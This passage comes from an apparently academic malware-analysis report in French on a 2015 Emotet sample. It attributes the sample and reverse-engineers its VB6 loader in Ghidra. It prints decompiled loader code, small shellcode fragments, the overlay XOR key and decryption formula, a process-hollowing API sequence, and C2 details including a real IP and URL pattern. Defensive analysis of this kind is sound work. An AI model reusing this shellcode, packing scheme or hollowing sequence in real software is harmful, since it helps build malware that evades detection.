Elle suit le modèle `/<hexadécimal>/<décimal>.php` relevé par VirusTotal, mais avec des valeurs différentes : ces deux nombres changent d'une exécution à l'autre, ou d'une machine à l'autre.

![Figure 26 - Requêtes POST envoyées à tour de rôle aux 11 serveurs](figures/fig26_requetes_post.png)

Le détail d'une requête (figure 27) montre :

- un User-Agent factice : `Mozilla/5.0 (compatible; MSIE 9.0; Windows NT 7.1; Trident/5.0)`. « Windows NT 7.1 » ne correspond à aucune version de Windows : la chaîne est codée en dur pour imiter Internet Explorer, et constitue un bon indicateur de détection ;
- un corps de 208 octets, illisible : les données envoyées au C2 sont chiffrées ;
- une réponse d'INetSim (trame 404), que le malware ignore.

![Figure 27 - Détail d'une requête POST vers 119.59.124.163:8080](figures/fig27_detail_post.png)

### 4.8 Bilan des hypothèses

La colonne « Statut » donne le résultat de l'analyse dynamique ; les compléments apportés par le reverse engineering (section 6) sont indiqués dans la colonne « Preuve ».

| Hypothèse | Statut | Preuve |
|---|---|---|
| 1. Relit son propre fichier | Confirmée | `ReadFile` sur `ocr.exe`, overlay compris (fig. 18, 19). Reverse : chemin lu dans le PEB, puis `Open`/`Get`/`Close` et découpage par le délimiteur dans `Main` (section 6.2) |
| 2. Déchiffre et exécute l'overlay | Forte présomption, confirmée en reverse | overlay lu par le PID 8328, dont l'image (0x10000, sans VB6) diffère du loader (fig. 19, 21). Reverse : `XorBytes` déchiffre l'overlay en un exécutable de 0x10000 octets en mémoire, que `RunPE` exécute par process hollowing (section 6.2) |
| 3. Copie dans le profil, injection dans `explorer.exe` | Partielle, confirmée en reverse | copie `{GUID}.exe` dans `AppData\Local` (fig. 24) ; processus émetteur des connexions non identifié en dynamique (fig. 17). Reverse : modèle de nom `{GUID}.exe` dans la charge, et injection d'un module dans `explorer.exe` par hook de `NtClose` (section 6.3) |
| 4. Persistance | Confirmée | clé Run (fig. 23). Reverse : chaîne `Software\Microsoft\Windows\CurrentVersion\Run` et modèle `{GUID}.exe` dans le module injecté (section 6.4) |
| 5. C2 par IP sur le port 8080 | Confirmée | 11 IP, POST HTTP (fig. 25, 26). Reverse : table des 11 IP, modèle d'URL et User-Agent dans le module injecté (section 6.4) |
| 6. `NOFAstb.exe` sur le système | Infirmée | aucun événement Procmon contenant `NOFAstb` : simple nom d'origine du projet |

---

## 5. Attribution et caractérisation

### 5.1 Famille de malware

L'échantillon est attribué à la famille **Emotet**, dans sa version de 2015, qui était alors un cheval de Troie bancaire diffusé par courriel. Cette attribution repose sur la convergence de plusieurs indices, dont la plupart ont été observés par nos soins :

- **Communication C2** (observée, figures 25 à 27) : une liste de 11 adresses IP codées en dur, toutes sur le port 8080, contactées à tour de rôle sans résolution DNS, par des requêtes POST vers des URL de la forme `/<hexadécimal>/<décimal>.php` au corps chiffré. Ce schéma est caractéristique de l'infrastructure d'Emotet à cette période.
- **Persistance** (observée, figure 24) : copie de l'exécutable dans `%LOCALAPPDATA%` sous un nom en forme de GUID, relancée par une valeur de même nom dans la clé Run de HKCU, sans droits administrateur. Le modèle de nom `{%08X-%04X-%04X-%04X-%08X%04X}.exe` figure en clair, une fois déchiffré, dans la charge (section 6.3).
- **Leurre** (observé, figure 16) : faux message d'erreur d'Adobe Reader et icône de document PDF, conformes aux campagnes Emotet de 2015 qui diffusaient de fausses factures en pièce jointe.
- **Chronologie** (observée, figure 5) : compilation le 31 mars 2015, en pleine période d'activité de cette version d'Emotet. La charge déchiffrée est compilée le 27 mars 2015 (section 6.2).
- **Configuration extraite** (reverse, section 6.4) : le module injecté contient la liste des 11 C2, le modèle d'URL `http://%u.%u.%u.%u:%u/%x/%d.php`, le User-Agent et la clé Run, ce qui relie directement le code aux comportements observés.
- **Renseignement externe** (VirusTotal) : 64 antivirus sur 71 détectent le fichier, soumis notamment sous les noms `emotet.exe` et `Win32.Emotet.zip`.

**Limites.** Le loader VB6 lui-même n'est pas propre à Emotet : ce type d'enveloppe (crypter) est partagé par de nombreuses familles. L'attribution repose donc sur le comportement de la charge, et non sur le loader. Les fonctions bancaires d'Emotet (vol d'identifiants, interception du trafic web) n'ont pas pu être observées, faute de réponse valide d'un vrai serveur C2.

### 5.2 Fonctionnalités observées

| Fonctionnalité | Description | Statut |
|---|---|---|
| Dissimulation | charge chiffrée en overlay, API absentes de la table d'imports, métadonnées factices ; dans la charge : API résolues par empreinte, chaînes chiffrées, module compressé | Observée (statique et reverse) |
| Anti-analyse | détection de débogueur via `PEB.BeingDebugged` signalée par capa à 0x404D00 | Non retrouvée en reverse : faux positif probable (section 6.2) |
| Leurre | faux message d'erreur Adobe Reader, icône PDF ; affiché par le second thread de la charge, à la première exécution seulement | Observée, expliquée en reverse (section 6.3) |
| Exécution en mémoire | relance de soi-même, image remplacée (process hollowing) | Forte présomption en dynamique, confirmée en reverse (section 6.2) |
| Persistance | copie dans `%LOCALAPPDATA%` + clé Run | Observée, retrouvée dans le module (section 6.4) |
| Communication C2 | POST HTTP chiffrés vers 11 IP sur le port 8080, nouvelle tentative toutes les 60 s, via WinInet | Observée, configuration extraite du module (section 6.4) |
| Injection | dans `explorer.exe`, signalée par VirusTotal | Non vérifiée en dynamique, confirmée en reverse : module injecté et hook de `NtClose` (section 6.3) |
| Élévation de privilèges | activation de `SeDebugPrivilege` | Reverse (section 6.3) |

### 5.3 Chaîne d'exécution

À partir des observations des sections précédentes, complétées par le reverse engineering, la chaîne d'exécution reconstituée est la suivante :

1. **Lancement** : la victime ouvre `ocr.exe`, présenté comme un document. Le programme VB6 (PID 5780) démarre et charge `msvbvm60.dll` (figure 21).
2. **Leurre** : un faux message d'erreur Adobe Reader s'affiche (figure 16). Le reverse montre qu'il est affiché par la charge, dans le PID 8328, après 560 ms (section 6.3).
3. **Relance** : le loader examine son propre fichier, puis crée une seconde instance de lui-même, le PID 8328 (figures 17 et 18).
4. **Extraction** : le PID 8328 lit l'intégralité de l'exécutable, overlay chiffré compris (figure 19).
5. **Remplacement en mémoire** : l'image du PID 8328 est remplacée par la charge déchiffrée, une image de 64 Ko qui ne dépend plus de VB6 et charge `ws2_32.dll` (figures 20 et 21). Présomption en dynamique, confirmée en reverse (`RunPE`, section 6.2).
6. **Injection** : la charge active `SeDebugPrivilege`, ouvre `explorer.exe` et y injecte un module, déclenché par un hook de `NtClose` (section 6.3).
7. **Installation** : une copie est déposée dans `%LOCALAPPDATA%\{47EBD130-...}.exe` et inscrite dans la clé Run (figure 24).
8. **Communication** : depuis `explorer.exe`, le module injecté contacte ses 11 serveurs C2 par des requêtes POST chiffrées, et recommence toutes les 60 secondes faute de réponse valide (figures 25 à 27, section 6.4).
9. **Redémarrage** : à chaque ouverture de session, la copie est relancée par la clé Run et la chaîne reprend.

Les indicateurs de compromission sont regroupés en section 7.

---

## 6. Reverse engineering

Outils : Ghidra (analyse automatique par défaut), sur la VM d'analyse, et deux scripts Python écrits pour ce TP, exécutés dans la VM sans jamais lancer l'échantillon : `dechiffre_overlay.py` (déchiffrement de l'overlay, section 6.2) et `decompresse_module.py` (extraction du module injecté, section 6.4). La décompilation complète (`ocr_decomp.c`) et le désassemblage (`ocr_listing.txt`) ont été exportés depuis Ghidra. Les adresses citées ci-dessous permettent de retrouver chaque preuve dans le projet Ghidra.

Les fonctions ont été renommées d'après leur rôle (tableau ci-dessous). Une copie renommée de la décompilation est fournie dans `ocr_decomp_renomme.c` : appels `Me.xxx` annotés, `param_1` renommé en `Me` dans les méthodes du formulaire, fonctions `Ordinal_xxx` suffixées par leur équivalent VB6. L'export d'origine `ocr_decomp.c` est conservé tel quel. Les extraits cités dans cette section proviennent de la copie renommée. Les lignes de gestion de pile et d'exceptions générées par VB6 y sont omises (`...`).

Ghidra décompile mal les appels de VB6 : les arguments empilés avant un appel apparaissent souvent dans l'appel suivant. Par exemple, les cinq arguments de `CallWindowProcA` sont affichés dans la ligne `__vbaSetSystemError(...)` qui la suit.

Le loader ne contient que 10 fonctions propres, plus 3 thunks vers `MSVBVM60.DLL` (`Ordinal_100`, `DllFunctionCall`, `__vbaChkstk`). Le reverse engineering permet de toutes les identifier.

### 6.1 Fonctions principales

**Structure du programme VB6.** Le point d'entrée `entry` (0x401430) appelle `Ordinal_100` de `MSVBVM60`, c'est-à-dire `ThunRTMain`, le démarrage standard d'un programme VB6. Le code utile est organisé en méthodes d'un formulaire. Une table de pointeurs (0x403DB4 à 0x403DC8) renvoie vers six petits stubs (0x403EE8 à 0x403F29), qui sautent chacun vers une fonction. L'ordre de cette table donne la position de chaque méthode dans la table virtuelle du formulaire (offsets 0x6F8 à 0x708), ce qui permet de relier les appels indirects du type `call [edx + 0x6fc]` aux fonctions correspondantes.

| Fonction | Nom proposé | Rôle | Preuves |
|---|---|---|---|
| `FUN_00406e00` | `Form_Load` | Gestionnaire d'événement du formulaire (vraisemblablement `Form_Load`) : appelle la méthode 0x6F8 (`Main`), puis une méthode de l'objet global VB (probablement `Unload`). | dernier pointeur de la table de méthodes (0x403DC8) ; appel `[*Me + 0x6f8]` |
| `FUN_004063c0` | `Main` (méthode 0x6F8) | Orchestration : chemin du programme, relecture du fichier, découpage, déchiffrement, exécution. | appels `__vbaFileOpen`, `__vbaGet3`, `__vbaFileClose`, puis `[*Me + 0x6fc]`, `[*Me + 0x700]`, `[*Me + 0x708]` |
| `FUN_00404970` | `GetOwnPath` | Construit un shellcode de 27 octets qui lit le chemin complet du programme dans le PEB, et l'exécute via `CallWindowProcA`. | 27 octets écrits un par un, dans le désordre, dans `DAT_00408080` (0x4049AC à 0x404B58) |
| `FUN_00406770` | `SplitStr` (méthode 0x6FC) | Découpe une chaîne selon un séparateur (`InStr`, `Mid`, `ReDim Preserve`). | boucle `__vbaInStr` / `Ordinal_632` (`Mid`) / `__vbaRedimPreserve` |
| `FUN_00406a30` | `DecryptStr` (méthode 0x700) | Convertit la chaîne en tableau d'octets (`StrConv vbFromUnicode`), appelle `XorBytes`, puis reconvertit le résultat. | `Ordinal_717` (`StrConv`) avec 0x80 puis 0x40 ; appel `[*Me + 0x704]` |
| `FUN_00406bc0` | `XorBytes` (méthode 0x704) | Boucle de déchiffrement XOR avec la clé de 32 chiffres (section 6.2). | instructions `XOR` à 0x406CA2, 0x406D58 et 0x406D5A |
| `FUN_00404d00` | `RunPE` (méthode 0x708) | Écrit un shellcode chiffré de 970 octets (0x3CA) dans un tableau, puis l'exécute via `CallWindowProcA` en lui passant l'adresse de l'exécutable déchiffré. | 485 écritures de mots de 16 bits ; appel final de `FUN_0040430c` |
| `FUN_00404be0` | `VarPtrHelper` | Construit un mini-shellcode de 20 octets qui renvoie l'adresse des données d'une variable VB6, et l'exécute via `CallWindowProcA`. Il sert à obtenir l'adresse des tableaux de shellcode et de la charge. | mots `0x448b, 0x0424, 0xc083...` écrits dans un tableau ; `Ordinal_563` (`VarType`) |
| `FUN_0040430c` | `CallWindowProcA` | Stub généré par VB6 pour la déclaration `Declare ... Lib "USER32" Alias "CallWindowProcA"` : au premier appel, résout la fonction via `DllFunctionCall`, puis y saute. | descripteur 0x4042F4 qui pointe vers `"USER32"` (0x4042D8) et `"CallWindowProcA"` (0x4042E4) |

`PatBlt` (gdi32) est déclarée (descripteur 0x404294), mais Ghidra n'identifie aucun appel vers elle. Comme les imports inutilisés de `MSVBVM60` (fonctions mathématiques `_CIsin`, `_CIcos`..., `__vbaVarForInit`), il s'agit vraisemblablement de code de remplissage, destiné à donner au programme l'apparence d'une application ordinaire.

Le stub de `CallWindowProcA` (`FUN_0040430c`) : au premier appel, le pointeur est nul et la fonction est résolue par `DllFunctionCall` à partir du descripteur `"USER32"` / `"CallWindowProcA"`.

```c
void CallWindowProcA(void)
{
  if (g_pfnCallWindowProcA == (code *)0x0) {
    UNRECOVERED_JUMPTABLE = (code *)DllFunctionCall(&Declare_USER32_CallWindowProcA);
    (*UNRECOVERED_JUMPTABLE)();
    return;
  }
  (*g_pfnCallWindowProcA)();
  return;
}
```

**`CallWindowProcA` sert à exécuter du code machine.** Les trois fonctions `GetOwnPath`, `VarPtrHelper` et `RunPE` utilisent le même procédé : elles écrivent des octets de code x86 dans un tableau VB6, puis appellent `CallWindowProcA(adresse_du_tableau, arg1, arg2, arg3, 0)`. Windows exécute alors ce tableau comme s'il s'agissait d'une procédure de fenêtre, et lui transmet les quatre arguments sur la pile. Ce détournement fonctionne parce que le programme n'active pas la protection DEP (`DllCharacteristics = 0`, section 3.3) : la mémoire des tableaux reste exécutable. L'hypothèse de la section 3.6 est confirmée.

Extrait de `VarPtrHelper` (`FUN_00404be0`) : 10 mots de 16 bits forment un code x86 de 20 octets, exécuté via `CallWindowProcA`. Le second argument vaut -1 si la variable est une chaîne (`VarType` = 8) ou un objet (9).

```c
void __cdecl VarPtrHelper(undefined4 param_1)
{
  ...
  __vbaAryConstruct2(local_30,&DAT_00404410,2);
  *local_24 = 0x448b;
  local_24[1] = 0x424;
  local_24[2] = 0xc083;
  local_24[3] = 0x8b08;
  local_24[4] = 0x3100;
  local_24[5] = 0x3bc9;
  local_24[6] = 0x244c;
  local_24[7] = 0x7408;
  local_24[8] = 0x8b02;
  local_24[9] = 0xc300;
  ...
  iVar1 = Ordinal_563_VarType(param_1);
  if (iVar1 == 8) { sVar2 = -1; }
  iVar1 = Ordinal_563_VarType(param_1);
  if (iVar1 == 9) { sVar2 = -1; }
  ...
  local_3c = (undefined1 *)CallWindowProcA();
  __vbaSetSystemError(local_24,param_1,iVar1,uVar3,uVar4);
  // = CallWindowProcA(code, variable, drapeau, 0, 0)
  ...
}
```

Le mini-shellcode de `VarPtrHelper`, une fois décodé :

```
8b 44 24 04    mov eax, [esp+4]     ; argument : adresse d'un VARIANT
83 c0 08       add eax, 8           ; champ de données du VARIANT
8b 00          mov eax, [eax]
31 c9          xor ecx, ecx
3b 4c 24 08    cmp ecx, [esp+8]     ; 2e argument : déréférencer une fois de plus ?
74 02          je  fin
8b 00          mov eax, [eax]
c3             ret                  ; renvoie l'adresse des données
```

Extrait de `GetOwnPath` (`FUN_00404970`). Les 27 octets sont écrits un par un, dans le désordre (index 0x1A, puis 0xB à 0xF, 1 à 0xA, 0x10 à 0x19, et enfin 0), ce qui empêche de lire le code en un seul bloc. Les valeurs ne figurent pas dans la décompilation : elles sont passées dans le registre `ECX` avant chaque appel à `__vbaUI1I2` (désassemblage, 0x4049AC à 0x404B58).

```c
void GetOwnPath(void)
{
  ...
  uVar1 = __vbaUI1I2();               // ECX = 0x00
  g_sc_GetOwnPath[0x1a] = uVar1;
  uVar1 = __vbaUI1I2();               // ECX = 0x0F
  g_sc_GetOwnPath[0xb] = uVar1;
  ...                                 // 24 autres octets
  uVar1 = __vbaUI1I2();               // ECX = 0x6A
  *g_sc_GetOwnPath = uVar1;
  local_20 = &g_pathBuffer;
  local_28[0] = 0x2011;
  __vbaStrVarCopy(local_28);
  __vbaStrMove();
  ...
  uVar2 = VarPtrHelper(local_28);     // adresse du shellcode
  ...
  uVar3 = VarPtrHelper(local_38);     // adresse de la chaîne de destination
  ...
  CallWindowProcA();
  __vbaSetSystemError(uVar2,uVar3,uVar4,uVar5,uVar6);
  // = CallWindowProcA(shellcode, chaine, 0, 0, 0)
  return;
}
```

Le shellcode de `GetOwnPath`, reconstitué à partir des 27 valeurs écrites dans le désordre :

```
6a 30          push 0x30
5e             pop esi
64 ad          lodsd eax, fs:[esi]  ; eax = PEB
8b 40 10       mov eax, [eax+0x10]  ; PEB->ProcessParameters
8b 70 3c       mov esi, [eax+0x3c]  ; ImagePathName.Buffer
0f b7 48 38    movzx ecx, word [eax+0x38] ; ImagePathName.Length
8b 7c 24 04    mov edi, [esp+4]     ; chaîne VB6 de destination
89 4f fc       mov [edi-4], ecx     ; longueur de la chaîne
fc             cld
f3 a4          rep movsb            ; copie du chemin
c3             ret
```

Le programme obtient donc le chemin de son propre exécutable directement dans le PEB, sans passer par `App.Path` ni par une API Windows, ce qui est plus discret.

### 6.2 Déchiffrement de la charge utile

**Logique de `Main` (`FUN_004063c0`).** En regroupant les appels au runtime, la fonction correspond au pseudo-code VB6 suivant. Les fonctions `Ordinal_xxx` sont identifiées d'après la numérotation des exports de `MSVBVM60.DLL` (`Ordinal_570` = `LOF`, `Ordinal_525` = `Space$`, `Ordinal_717` = `StrConv`, `Ordinal_631`/`632` = `Mid$`/`Mid`, `Ordinal_516` = `Asc`) :

```vb
On Error Resume Next                         ' __vbaOnError(-1)
chemin = GetOwnPath()                        ' FUN_00404970, PEB->ImagePathName
Open chemin For Binary As #13                ' __vbaFileOpen
buf = Space$(LOF(13))                        ' Ordinal_570 (LOF), Ordinal_525 (Space$)
Get #13, , buf                               ' __vbaGet3
Close #13                                    ' __vbaFileClose
parts = Me.SplitStr(buf, "5665778782565768827838")           ' 0x40649C, méthode 0x6FC
clair = Me.DecryptStr(parts(1), "57576736879580478257258376974939")  ' 0x406525, méthode 0x700
octets = StrConv(clair, vbFromUnicode)       ' Ordinal_717, 0x80
Me.RunPE octets, 0, 0                        ' méthode 0x708
```

Extrait de la décompilation de `Main` (`FUN_004063c0`) :

```c
void __cdecl Main(int *Me)
{
  ...
  __vbaOnError();                       // On Error Resume Next (-1)
  ...
  GetOwnPath();                         // chemin du programme
  ...
  __vbaFileOpen();                      // Open ... For Binary As #13 (0xd)
  ...
  local_50 = Ordinal_570_LOF();         // LOF(13)
  Ordinal_525_SpaceStr();               // Space$(...)
  ...
  __vbaGet3();                          // Get #13, , buf
  ...
  __vbaFileClose();                     // Close #13
  ...
  local_8c = (**(code **)(*Me + 0x6fc)) /* Me.SplitStr */();
  ...
  local_90 = (int *)(**(code **)(*Me + 0x700)) /* Me.DecryptStr */();
  ...
  Ordinal_717_StrConv(&local_70,&local_60,0x80,0);   // vbFromUnicode
  __vbaVar2Vec(&local_74,&local_70);
  __vbaAryMove(&local_3c,&local_74);
  ...
  (**(code **)(*Me + 0x708)) /* Me.RunPE */(Me,&local_3c,0,0,&local_88);
  ...
}
```

Les deux constantes ne figurent pas dans la décompilation. Elles se lisent dans le désassemblage :

```
0040649c  ba 84 45 40 00   MOV  EDX, u"5665778782565768827838"
004064a4  ff 15 04 11 40 00 CALL __vbaStrCopy
...
004064c2  ff 92 fc 06 00 00 CALL dword ptr [EDX + 0x6fc]      ; Me.SplitStr
...
00406525  ba b8 45 40 00   MOV  EDX, u"57576736879580478257258376974939"
0040652d  ff 15 04 11 40 00 CALL __vbaStrCopy
```

Le délimiteur (`u"5665778782565768827838"` à 0x404584) et la clé (`u"57576736879580478257258376974939"` à 0x4045B8) sont chargés par `MOV EDX, ...` aux adresses 0x40649C et 0x406525. `parts(1)` est le deuxième élément du découpage, c'est-à-dire le bloc situé entre les deux délimiteurs de l'overlay (section 3.5). Cela confirme l'hypothèse 1 : le programme relit bien son propre fichier.

**Algorithme de `XorBytes` (`FUN_00406bc0`).** Le désassemblage de 0x406C0C à 0x406DA7 se traduit ainsi :

```vb
L = Len(cle)
For j = 1 To L
    k = Asc(Mid$(cle, j, 1)) Xor &HFF                 ' 0x406C94 - 0x406CA2
    For i = LBound(d) + (j - 1) To UBound(d) Step L
        d(i) = (d(i) Xor k) Xor (i And &HFF)          ' 0x406D4B - 0x406D5A
    Next i
Next j
```

`DecryptStr` (`FUN_00406a30`) se contente d'encadrer `XorBytes` par deux conversions :

```c
void __cdecl DecryptStr(int *Me,undefined4 *param_2,undefined4 *param_3,undefined4 *param_4)
{
  ...
  iVar1 = __vbaLenBstr(*param_3);       // Len(cle)
  iVar2 = __vbaLenBstr(*param_2);       // Len(donnees)
  if (iVar2 != 0 && iVar1 != 0) {
    ...
    Ordinal_717_StrConv(local_30,local_44,0x80,0);   // vbFromUnicode -> octets
    __vbaVar2Vec(&local_34,local_30);
    __vbaAryMove(&local_20,&local_34);
    ...
    iVar1 = (**(code **)(*Me + 0x704)) /* Me.XorBytes */(Me,&local_20,*param_3);
    ...
    Ordinal_717_StrConv(local_30,local_44,0x40,0);   // vbUnicode -> chaîne
    ...
  }
  ...
}
```

La décompilation de `XorBytes` par Ghidra est en partie illisible (des octets de code y sont affichés comme des chaînes). Le désassemblage, en revanche, montre clairement le calcul :

```
00406c82  CALL  Ordinal_631_MidStr          ; Mid$(cle, j, 1)
00406c94  CALL  Ordinal_516_Asc             ; Asc(...)
00406c9a  MOVZX DX, byte ptr [EBP-0x1c]     ; &HFF
00406ca2  XOR   ECX, EDX                    ; k = Asc(...) Xor &HFF
...
00406d34  PUSH  u"&HFF"
00406d39  CALL  __vbaI4Str                  ; &HFF
00406d4b  AND   ECX, ESI                    ; &HFF And i
00406d4d  MOV   DL, byte ptr [EAX + EBX]    ; d(i)
00406d53  AND   EAX, 0xff                   ; k
00406d58  XOR   EDX, EAX                    ; d(i) Xor k
00406d5a  XOR   ECX, EDX                    ; ... Xor (i And &HFF)
00406d6d  MOV   byte ptr [EDX + ECX], AL    ; d(i) = résultat
00406d72  ADD   EDX, ESI                    ; i = i + Len(cle)
```

Chaque octet est donc combiné par XOR avec le caractère de la clé correspondant à sa position, inversé (`Xor &HFF`), et avec l'octet de poids faible de sa position. Cela s'écrit aussi :

```
clair[i] = chiffré[i] XOR cle[i mod 32] XOR (0xFF - (i mod 256))
```

C'est exactement le schéma déduit à l'aveugle en analyse statique, à partir des octets de l'en-tête PE. Il est maintenant établi par le code. Appliqué au début du bloc, il redonne l'en-tête d'un second exécutable :

- `MZ`, stub DOS « This program cannot be run in DOS mode », Rich header, signature `PE` à l'offset 0xB0 ;
- PE32, Intel i386, 4 sections ;
- linker 9.0 (Visual Studio 2008), donc une chaîne de compilation différente du loader VB6 ;
- `TimeDateStamp` `0x5514F001` : 27 mars 2015, 05:52:01 UTC, soit 4 jours avant le loader ;
- point d'entrée RVA 0x1650, `ImageBase` 0x400000.

La même clé appliquée à la fin du bloc (0xC8D0 - 0xC8FF) donne uniquement des zéros, ce qui correspond au bourrage de fin d'une section PE.

**Déchiffrement complet du bloc.** Le script `dechiffre_overlay.py`, exécuté dans la VM d'analyse, reproduit `SplitStr` puis `XorBytes` sans rien exécuter, et écrit le résultat dans `payload.bin`. La charge obtenue est restée dans la VM. Ses caractéristiques (figures ci-dessous) :

- `PE32 executable for MS Windows 5.00 (GUI), Intel i386, 4 sections`, 50 176 octets ;
- compilée le 27 mars 2015 à 05:52:01 UTC (`rabin2` affiche 01:52:01, heure locale de la VM), ce qui confirme la valeur lue sur les 256 premiers octets ;
- code C (`lang c`), ASLR et DEP activés (`pic true`, `nx true`), pas d'overlay, pas de signature ;
- sections : `.text` (0x3200 octets, r-x), `.rdata` (0x200, r--), `.data` (0x8800 soit 34 Ko, rw-), `.reloc` (0x400) ;
- **aucune fonction importée** (`rabin2 -i` ne renvoie rien).

| Empreinte de `payload.bin` | Valeur |
|---|---|
| MD5 | `3fbf0b0ccefbc7421aadf5f439e34882` |
| SHA-256 | `d746baede2c747ba668d4a0e628d8af02850839e55986e7603330d273ae6cc98` |

Deux points ressortent. D'abord, un exécutable Windows sans aucune table d'imports doit retrouver lui-même les fonctions Windows qu'il utilise, typiquement en parcourant les modules chargés via le PEB et en comparant des empreintes (hash) de noms de fonctions. Ensuite, la section `.data` occupe à elle seule plus des deux tiers du fichier, alors que le code (`.text`) ne fait que 12,5 Ko : elle contient vraisemblablement des données chiffrées (configuration, liste des C2, chaînes, voire un module supplémentaire). Ces deux hypothèses sont examinées en section 6.3.

![Type et informations générales de payload.bin (Kali/KVM)](figures/kali11_payload_info.png)

![Sections et imports de payload.bin (Kali/KVM)](figures/kali12_payload_sections_imports.png)

**Shellcode chiffré de `RunPE` (`FUN_00404d00`).** Les 970 octets écrits par cette fonction forment un second niveau de chiffrement. Seuls le début et la fin sont en clair :

```
0x000  55              push ebp
0x001  89 e5           mov ebp, esp
0x003  e8 a4 03 00 00  call 0x3ac            ; empile l'adresse 0x008 (corps chiffré)
...
0x3b0  be 5c 01 a5 40  mov esi, 0x40a5015c   ; clé XOR sur 32 bits
0x3b5  8b 3c 24        mov edi, [esp]        ; edi = 0x008
0x3b8  b8 a4 03 00 00  mov eax, 0x3a4        ; 932 octets
0x3bd  83 e8 04        sub eax, 4
0x3c0  31 37           xor [edi], esi        ; déchiffre 4 octets
0x3c2  83 c7 04        add edi, 4
0x3c5  85 c0           test eax, eax
0x3c7  75 f4           jnz 0x3bd
0x3c9  c3              ret                   ; "retourne" sur le corps déchiffré
```

Dans la décompilation, ces octets apparaissent comme 485 affectations de mots de 16 bits dans un tableau membre du formulaire (`Me + 0x44`). Extrait :

```c
void __cdecl RunPE(int Me,undefined4 *param_2,undefined4 param_3,undefined4 param_4)
{
  ...
  **(undefined2 **)(Me + 0x44) = 0x8955;                       // 55 89    push ebp / mov ebp,esp
  *(undefined2 *)(*(int *)(Me + 0x44) + 2) = 0xe8e5;           // e5 e8    ... call
  *(undefined2 *)(*(int *)(Me + 0x44) + 4) = 0x3a4;            // a4 03    +0x3a4
  *(undefined2 *)(*(int *)(Me + 0x44) + 6) = 0;
  *(undefined2 *)(*(int *)(Me + 0x44) + 8) = 0xd7b5;           // début du corps chiffré
  ...                                                          // 475 lignes
  *(undefined2 *)(*(int *)(Me + 0x44) + 0x3b0) = 0x5cbe;       // be 5c 01 a5 40 : mov esi, 0x40a5015c
  *(undefined2 *)(*(int *)(Me + 0x44) + 0x3b2) = 0xa501;
  ...
  *(undefined2 *)(*(int *)(Me + 0x44) + 0x3c8) = 0xc3f4;       // f4 c3 : fin de jnz, ret
  local_24 = *(undefined4 *)(Me + 0x44);
  local_2c[0] = 0x4002;
  uVar1 = VarPtrHelper(local_2c);           // adresse du shellcode
  __vbaAryLock(local_1c,*param_2);
  ...
  local_34 = *(int *)(local_1c[0] + 6) + uVar3;
  local_3c[0] = 0x4011;
  uVar2 = VarPtrHelper(local_3c);           // adresse du premier octet de l'exécutable déchiffré
  __vbaAryUnlock(local_1c);
  uVar4 = 0;
  CallWindowProcA();
  __vbaSetSystemError(uVar1,uVar2,param_3,param_4,uVar4);
  // = CallWindowProcA(shellcode, exécutable, 0, 0, 0)
  return;
}
```

Le corps (0x008 à 0x3AB) est déchiffré par un XOR de chaque double mot avec `0x40A5015C`. Une fois déchiffré, sans être exécuté, il contient en clair les noms des fonctions qu'il utilise :

`kernel32`, `CreateProcessW`, `NtUnmapViewOfSection`, `ntdll`, `NtAllocateVirtualMemory`, `NtWriteVirtualMemory`, `NtGetContextThread`, `NtSetContextThread`, `NtResumeThread`, `TerminateProcess`, `GetExitCodeProcess`, `GetCommandLineW`.

**Résolution des API.** Le shellcode ne parcourt pas `PEB.Ldr` et n'utilise pas `GetProcAddress`. Sa fonction de résolution (offset 0x27C) parcourt la table d'imports du loader à partir de 0x401000. Elle y cherche le pointeur dont le code commence par `55 8B EC 83 EC 0C 56 8D`, c'est-à-dire le prologue de `DllFunctionCall` dans `MSVBVM60`, puis appelle cette fonction avec un faux descripteur de déclaration VB6 (nom de la DLL, nom de la fonction) construit sur la pile. Le shellcode réutilise ainsi le mécanisme de résolution de VB6 lui-même.

**Process hollowing.** Le corps déchiffré enchaîne :

1. `NtAllocateVirtualMemory` : zone de travail de 0x1000 octets dans le processus courant (structures `STARTUPINFO`, `PROCESS_INFORMATION`, `CONTEXT`) ;
2. lecture de l'en-tête de l'exécutable déchiffré : `e_lfanew`, `ImageBase`, `SizeOfImage`, `SizeOfHeaders`, nombre et table des sections ;
3. si aucune cible n'est fournie (2e argument à 0, ce qui est le cas ici), lecture du chemin du programme dans le PEB (`fs:[0x30]` puis `+0x10`, puis `+0x3C`) ;
4. `CreateProcessW` sur ce chemin avec l'indicateur `CREATE_SUSPENDED` (4) : création d'une seconde instance suspendue de `ocr.exe` ;
5. `NtUnmapViewOfSection` : retrait de l'image d'origine dans ce processus ;
6. `NtAllocateVirtualMemory` à l'`ImageBase` de la charge, avec `MEM_COMMIT | MEM_RESERVE` (0x3000) et `PAGE_EXECUTE_READWRITE` (0x40) ;
7. `NtWriteVirtualMemory` : copie des en-têtes, puis de chaque section à son adresse virtuelle ;
8. `NtGetContextThread` (`CONTEXT_FULL` = 0x10007), écriture de la nouvelle `ImageBase` dans le PEB du processus cible (`Ebx + 8`), puis `Eax` = `ImageBase + AddressOfEntryPoint` ;
9. `NtSetContextThread` puis `NtResumeThread` : la charge démarre dans le processus `ocr.exe` vidé ;
10. `GetExitCodeProcess` : si le processus s'est déjà arrêté, ou si une étape a échoué (`TerminateProcess`), tout recommence.

C'est exactement ce qu'a montré l'analyse dynamique : un second `ocr.exe` (PID 8328), créé par le premier et portant les mêmes métadonnées (section 4.4), dont l'image en mémoire passe à 0x10000 octets sans moteur VB6 (section 4.5). Le process hollowing, posé en hypothèse, est confirmé : la charge s'exécute dans une copie de `ocr.exe` et non directement dans `explorer.exe`. L'éventuelle injection ultérieure dans `explorer.exe` relève de la charge elle-même.

**Correction des résultats de capa.** Le shellcode déchiffré ne lit pas `PEB.BeingDebugged` et ne parcourt pas `PEB.Ldr` : son seul accès au PEB sert à lire le chemin du programme. Les détections de capa à 0x404D00 (section 3.8) portent sur le code VB6 qui écrit le shellcode chiffré octet par octet. Ce sont vraisemblablement des faux positifs, provoqués par les centaines d'écritures à des offsets constants dans un seul bloc de base. Aucun mécanisme d'anti-débogage n'a été trouvé dans le loader. Le contournement par ScyllaHide prévu au tableau 1 n'est donc a priori pas nécessaire, ce qu'un passage sous x32dbg permettrait de confirmer.

### 6.3 Analyse de la charge utile

**Entropie et chaînes.** Les mesures sur `payload.bin` (figures ci-dessous) :

| Section | Taille | Entropie | Interprétation |
|---|---|---|---|
| `.text` | 0x3200 | 6,49 | code machine ordinaire |
| `.rdata` | 0x200 | 0,14 | quasiment vide : ni noms d'API, ni chaînes, ni table d'imports |
| `.data` | 0x8800 | 7,24 | données chiffrées ou compressées |
